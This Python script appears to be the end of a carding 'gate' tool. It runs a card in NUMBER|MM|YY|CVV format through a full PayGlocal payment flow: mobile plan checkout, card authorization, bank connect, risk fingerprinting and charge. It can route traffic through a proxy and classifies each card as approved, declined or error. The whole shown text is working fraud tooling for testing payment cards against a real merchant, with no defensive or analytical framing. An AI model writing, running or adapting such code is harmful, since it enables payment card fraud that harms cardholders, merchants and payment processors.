def run(card: Card, number: str = DEFAULT_NUMBER, proxy: Optional[str] = None,
        amount_inr: float = PLAN_AMOUNT_INR,
        amount_usd: float = PLAN_AMOUNT_USD) -> dict:
    t = Timer()
    f = Flow()
    f.session = requests.Session()
    if proxy:
        f.session.proxies = {"http": proxy, "https": proxy}

    charge_raw = {}
    risk_raw = {}
    bank_raw = {}
    pg_init_raw = {}
    paynow_raw = {}

    try:
        warm(f, t)
        plans_ref = lookup_and_plans(f, number, t)
        picked = find_plan(f.plans, amount_inr)
        if not picked:
            plan_keys = list(f.plans.keys())[:10] if isinstance(f.plans, dict) else []
            raise FlowError(
                "plan_select",
                f"no plan at ₹{amount_inr} | keys={plan_keys}"
            )

        checkout(f, plans_ref, number, picked["key"], t)
        payment_url = pay(f, plans_ref, number, picked["key"], t)
        form_url, form_data = redirect(f, payment_url, plans_ref, t)
        pay_ref = pay_portal(f, form_url, form_data, t)
        x_token = authorize(f, pay_ref, card, t)
        html_form = confirm_card(f, pay_ref, x_token, card, t)
        gl_token, bank_raw = bank_connect(f, pay_ref, html_form, t)
        gl_ref = f"https://api.payglocal.com/gl/payflow-ui/?x-gl-token={gl_token}"

        pg_init_body = pg_init(f, gl_token, gl_ref, t)
        pg_init_raw = pg_init_body if isinstance(pg_init_body, dict) else {}
        st_pg, rs_pg = extract_status_error(pg_init_raw)
        if st_pg in ("REQUEST_ERROR", "SYSTEM_ERROR", "FAILED", "ERROR"):
            raise CardDeclined("pg_init",
                               f"pg_init session dead: {pg_init_raw.get('message') or st_pg} ({rs_pg})",
                               {"pg_init": pg_init_raw})

        cb = extract_callback_token_valid(pg_init_raw)
        if cb:
            gl_token = cb
            gl_ref = f"https://api.payglocal.com/gl/payflow-ui/?x-gl-token={gl_token}"

        paynow_body = paynow(f, gl_token, gl_ref, t)
        paynow_raw = paynow_body if isinstance(paynow_body, dict) else {}
        st_pn, rs_pn = extract_status_error(paynow_raw)

        if st_pn in ("GENERAL_DECLINE", "DECLINED", "ISSUER_DECLINE",
                     "REJECTED", "DENIED", "BLOCKED", "FRAUD",
                     "CARD_DECLINED", "RISK_DECLINE"):
            pn_msg = paynow_raw.get("message") or st_pn
            t.mark("paynow", False, str(pn_msg)[:40])
            raise CardDeclined("paynow", pn_msg, {"paynow": paynow_raw})

        if st_pn in ("REQUEST_ERROR", "SYSTEM_ERROR", "FAILED", "ERROR"):
            if VERBOSE and not QUIET:
                print(f"   ⚠  paynow session issue: {st_pn} {rs_pn}",
                      file=sys.stderr, flush=True)

        cb = extract_callback_token_valid(paynow_raw)
        if cb:
            gl_token = cb
            gl_ref = f"https://api.payglocal.com/gl/payflow-ui/?x-gl-token={gl_token}"

        kid, risk_raw = risk_fp(f, gl_token, gl_ref, t)
        result, charge_raw = charge(f, gl_token, gl_ref, kid, card, t)

        gw_status = str(result.get("status") or "").upper()
        reason_code = str(result.get("reasonCode") or result.get("reason") or "").strip()
        gw_msg = str(result.get("message") or "").strip()
        endpoint_used = result.get("_endpoint", "")

        classified = classify_status(gw_status, gw_msg, reason_code, result)
        elapsed = round(time.time() - t.start, 2)
        actual_inr = picked["amount"]

        out = {
            "ok": classified["ok"],
            "gate": GATE_NAME,
            "outcome": classified["outcome"],
            "status_text": classified["status_text"],
            "gateway_status": gw_status or "EMPTY",
            "message": classified["message"],
            "reason": reason_code,
            "number": number,
            "amount": amount_usd,
            "currency": "USD",
            "amount_inr": actual_inr,
            "card": card.masked(),
            "endpoint": endpoint_used,
            "elapsed": elapsed,
            "stages": t.stages,
            "raw_response": charge_raw,
            "risk_fp_response": risk_raw,
            "pg_init_response": pg_init_raw,
            "paynow_response": paynow_raw,
            "bank_connect_response": bank_raw,
            "ts": int(time.time()),
        }
        if "3ds" in classified and classified["3ds"]:
            out["3ds"] = classified["3ds"]
        return out

    except CardDeclined as e:
        elapsed = round(time.time() - t.start, 2)
        payload = e.payload or {}
        raw_resp = payload
        if e.stage == "paynow" and "paynow" in payload:
            pn = payload["paynow"]
            raw_resp = {"stage": "paynow", "status": pn.get("status"),
                        "reasonCode": pn.get("reasonCode"),
                        "message": pn.get("message"),
                        "gid": pn.get("gid"), "timestamp": pn.get("timestamp")}
        elif e.stage == "pg_init" and "pg_init" in payload:
            pg = payload["pg_init"]
            raw_resp = {"stage": "pg_init", "status": pg.get("status"),
                        "reasonCode": pg.get("reasonCode"),
                        "message": pg.get("message"), "gid": pg.get("gid")}

        return {
            "ok": False, "gate": GATE_NAME, "outcome": "declined",
            "status_text": "DECLINED",
            "gateway_status": "DECLINED_AT_CONFIRM",
            "stage": e.stage, "message": e.msg,
            "number": number, "amount": amount_usd, "currency": "USD",
            "amount_inr": amount_inr, "card": card.masked(),
            "elapsed": elapsed, "stages": t.stages,
            "raw_response": raw_resp, "risk_fp_response": risk_raw,
            "pg_init_response": pg_init_raw, "paynow_response": paynow_raw,
            "bank_connect_response": bank_raw, "ts": int(time.time()),
        }
    except FlowError as e:
        elapsed = round(time.time() - t.start, 2)
        payload = e.payload or {}
        return {
            "ok": False, "gate": GATE_NAME, "outcome": "error",
            "status_text": "ERROR", "stage": e.stage, "message": e.msg,
            "number": number, "amount": amount_usd, "currency": "USD",
            "amount_inr": amount_inr, "card": card.masked(),
            "elapsed": elapsed, "stages": t.stages,
            "raw_response": payload.get("raw", payload),
            "risk_fp_response": risk_raw, "pg_init_response": pg_init_raw,
            "paynow_response": paynow_raw, "bank_connect_response": bank_raw,
            "ts": int(time.time()),
        }
    except Exception as e:
        elapsed = round(time.time() - t.start, 2)
        return {
            "ok": False, "gate": GATE_NAME, "outcome": "error",
            "status_text": "ERROR", "stage": "unknown",
            "message": str(e)[:200],
            "number": number, "amount": amount_usd, "currency": "USD",
            "amount_inr": amount_inr, "card": card.masked(),
            "elapsed": elapsed, "stages": t.stages,
            "raw_response": {}, "risk_fp_response": risk_raw,
            "pg_init_response": pg_init_raw, "paynow_response": paynow_raw,
            "bank_connect_response": bank_raw, "ts": int(time.time()),
        }
    finally:
        try:
            f.session.close()
        except Exception:
            pass


def main():
    global VERBOSE, QUIET
    p = argparse.ArgumentParser(prog="payglocal")
    p.add_argument("card", nargs="?", default=None)
    p.add_argument("--number", default=DEFAULT_NUMBER)
    p.add_argument("--proxy", default=None)
    p.add_argument("--amount-inr", type=float, default=PLAN_AMOUNT_INR)
    p.add_argument("--pretty", "-p", action="store_true")
    p.add_argument("--verbose", "-v", action="store_true")
    p.add_argument("--quiet", "-q", action="store_true")
    args = p.parse_args()
    VERBOSE = args.verbose
    QUIET = args.quiet

    card_raw = args.card
    if not card_raw:
        print("Enter card (NUMBER|MM|YY|CVV):", file=sys.stderr, flush=True)
        try:
            card_raw = input().strip()
        except (KeyboardInterrupt, EOFError):
            print(json.dumps({"ok": False, "error": "cancelled"}))
            sys.exit(1)
    if not card_raw:
        print(json.dumps({"ok": False, "error": "no_card"}))
        sys.exit(1)
    try:
        card = Card.parse(card_raw)
    except ValueError as e:
        print(json.dumps({"ok": False, "error": "invalid_card", "message": str(e)}))
        sys.exit(1)

    result = run(card, number=args.number, proxy=args.proxy,
                 amount_inr=args.amount_inr)
    if args.pretty:
        print(json.dumps(result, indent=2, default=str))
    else:
        print(json.dumps(result, default=str))


if __name__ == "__main__":
    main()